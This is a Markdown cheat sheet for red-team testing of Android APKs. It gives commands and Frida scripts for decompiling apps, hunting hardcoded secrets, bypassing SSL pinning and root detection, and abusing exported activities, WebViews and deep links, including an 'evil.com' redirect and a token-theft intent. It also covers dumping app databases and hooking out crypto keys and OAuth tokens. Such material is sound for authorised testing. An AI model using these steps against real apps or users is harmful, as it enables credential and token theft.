# APK Red Team — Android Application Security Testing

## Setup and Decompilation

```bash
# Decompile APK with apktool (resources + manifest)
apktool d target.apk -o target-decompiled/

# Java source decompilation with jadx
jadx -d target-jadx/ target.apk

# Combined: jadx-gui for interactive browsing
jadx-gui target.apk

# Extract APK components
unzip target.apk -d target-raw/
```

## Manifest Analysis

```bash
# AndroidManifest.xml — critical file
cat target-decompiled/AndroidManifest.xml

# Check for dangerous flags
grep -E "android:exported=\"true\"" target-decompiled/AndroidManifest.xml
grep -E "android:debuggable=\"true\"" target-decompiled/AndroidManifest.xml
grep -E "android:allowBackup=\"true\"" target-decompiled/AndroidManifest.xml
grep -E "android:networkSecurityConfig" target-decompiled/AndroidManifest.xml
grep -E "android:usesCleartextTraffic=\"true\"" target-decompiled/AndroidManifest.xml

# Find exported components (Activity, Service, BroadcastReceiver, ContentProvider)
grep -E "<activity|<service|<receiver|<provider" target-decompiled/AndroidManifest.xml | \
  grep -v "android:exported=\"false\""
```

## Secret and API Key Extraction

```bash
# Search decompiled code for secrets
grep -r "api_key\|apikey\|api-key" target-jadx/ --include="*.java" -l
grep -r "secret\|password\|token\|credential" target-jadx/ --include="*.java" -i -l

# AWS keys
grep -rP "AKIA[0-9A-Z]{16}" target-jadx/

# Firebase config
grep -r "firebase\|firebaseio\|google-services" target-jadx/ -l
cat target-raw/assets/google-services.json 2>/dev/null || true
grep -r "firebaseapp.com\|googleapis.com" target-jadx/ | grep -i "key\|secret\|token"

# Hardcoded URLs (find internal endpoints)
grep -rP "https?://[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}" target-jadx/ | \
  grep -v "schema.org\|w3.org\|android.com\|google.com" | sort -u

# Crypto keys
grep -rP "(DES|AES|RSA)[^a-z].*key\s*=\s*['\"][^'\"]{8,}" target-jadx/ -i
```

## Network Security Config

```bash
# Find network security config
cat target-decompiled/res/xml/network_security_config.xml 2>/dev/null

# Check for certificate pinning
grep -r "certificateTransparency\|trust-anchors\|pin-set\|pin" target-decompiled/res/xml/ 2>/dev/null
grep -r "CertificatePinner\|ssl\|TrustManager\|HostnameVerifier" target-jadx/ -i | head -20

# SSL pinning bypass (using Frida)
frida -U -f com.target.app \
  --script scripts/bypass-ssl-pinning.js  # Use community bypass script
```

## Dynamic Analysis Setup

```bash
# Start Android emulator or connect device
adb devices

# Install APK
adb install target.apk

# Enable Burp as proxy
adb shell settings put global http_proxy 192.168.1.X:8080

# Install Burp CA certificate
adb push cacert.der /sdcard/
adb shell "am start -n com.android.settings/.Settings\$SecuritySettingsActivity"

# Intercept HTTPS with Burp
# If certificate pinning: use Frida + objection

# Objection (Frida-based) — PIN bypass + exploration
objection --gadget "com.target.app" explore
# In objection shell:
android sslpinning disable
android root disable  # Bypass root detection
```

## Exported Activity Testing

```bash
# Launch exported activities directly
adb shell am start -n "com.target.app/.AdminActivity"
adb shell am start -n "com.target.app/.WebViewActivity" --es url "http://evil.com"
adb shell am start -n "com.target.app/.ResetPasswordActivity" --es token "GUESS"

# Deep link testing
adb shell am start -a android.intent.action.VIEW \
  -d "target://reset-password?token=FUZZ"

# Content provider testing
adb shell content query --uri "content://com.target.app.provider/users"
adb shell content query --uri "content://com.target.app.provider/users/1"
```

## WebView Vulnerabilities

```java
// Look for in decompiled code
webView.addJavascriptInterface(new BridgeObject(), "bridge")
webView.getSettings().setJavaScriptEnabled(true)
webView.getSettings().setAllowFileAccess(true)
webView.getSettings().setAllowFileAccessFromFileURLs(true)
webView.loadUrl("file:///android_asset/...")
```

```bash
# If WebView with JS interface and file access:
# Attack: Load file:///data/data/com.target.app/ via reflected URL
adb shell am start -n "com.target.app/.WebViewActivity" \
  --es url "file:///data/data/com.target.app/shared_prefs/credentials.xml"

# JavaScript bridge exploitation (if addJavascriptInterface found)
# Craft page that calls bridge.getSensitiveData() or similar
```

## Deep Link Injection

```bash
# Find deep links in manifest
grep -E "android.intent.action.VIEW|android:scheme|android:host|android:pathPattern" \
  target-decompiled/AndroidManifest.xml

# Test deep link injection for open redirect
adb shell am start -a android.intent.action.VIEW \
  -d "app://target.com/resetPassword?next=evil.com"

# OAuth deep link token theft
adb shell am start -a android.intent.action.VIEW \
  -d "target://oauth/callback?code=STOLEN_CODE"
```

## Data Storage Testing

```bash
# Check for sensitive data in app storage (requires rooted device or emulator)
adb shell run-as com.target.app

# SharedPreferences
cat /data/data/com.target.app/shared_prefs/*.xml

# SQLite databases
ls /data/data/com.target.app/databases/
sqlite3 /data/data/com.target.app/databases/users.db ".tables"
sqlite3 /data/data/com.target.app/databases/users.db "SELECT * FROM users LIMIT 5"

# External storage
ls /sdcard/Android/data/com.target.app/

# Check for sensitive data in logs
adb logcat | grep -i "password\|token\|key\|secret\|email" com.target.app:V *:S
```

## Frida Dynamic Instrumentation

```javascript
// Bypass root detection
Java.perform(function() {
  var RootBeer = Java.use("com.scottyab.rootbeer.RootBeer");
  RootBeer.isRooted.overload().implementation = function() {
    return false;
  };
});

// Hook crypto operations to extract keys
Java.perform(function() {
  var Cipher = Java.use("javax.crypto.Cipher");
  Cipher.init.overload("int", "java.security.Key").implementation = function(mode, key) {
    var keyBytes = key.getEncoded();
    console.log("[Crypto Key] " + bytesToHex(keyBytes));
    this.init(mode, key);
  };
});

// Extract OAuth tokens from memory
Java.perform(function() {
  var OAuthManager = Java.use("com.target.app.auth.OAuthManager");
  OAuthManager.getAccessToken.implementation = function() {
    var result = this.getAccessToken();
    console.log("[Access Token] " + result);
    return result;
  };
});
```

## Common APK Vulnerabilities

| Vulnerability | Severity | Check |
|--------------|----------|-------|
| Hardcoded API keys | Critical | grep in jadx output |
| Debuggable flag | High | AndroidManifest.xml |
| Exported Activity without permission | High | Manifest + am start test |
| WebView + JS interface + file access | Critical | Java code review |
| Cleartext traffic | Medium | network_security_config.xml |
| Weak crypto (DES, MD5, ECB) | High | Java code grep |
| SQLite unencrypted with PII | High | adb shell inspection |
| Log sensitive data | Medium | adb logcat |
| Backup enabled | Medium | allowBackup="true" in Manifest |
| Deep link without validation | Medium | Intent filter + am start test |

## Tools Summary

```
apktool          — Decompile APK (resources + smali)
jadx / jadx-gui  — Java source decompilation
adb              — Android debug bridge
objection        — Frida-based exploration framework
Frida            — Dynamic instrumentation toolkit
Burp Suite       — HTTP proxy for traffic interception
MobSF            — Automated mobile security framework
drozer           — Android attack framework
```

## MobSF Quick Scan

```bash
# Start MobSF (Docker)
docker run -it -p 8000:8000 opensecurity/mobile-security-framework-mobsf

# Upload APK via web UI: http://localhost:8000
# Or API
curl -F "file=@target.apk" http://localhost:8000/api/v1/upload \
  -H "Authorization: TOKEN"
```
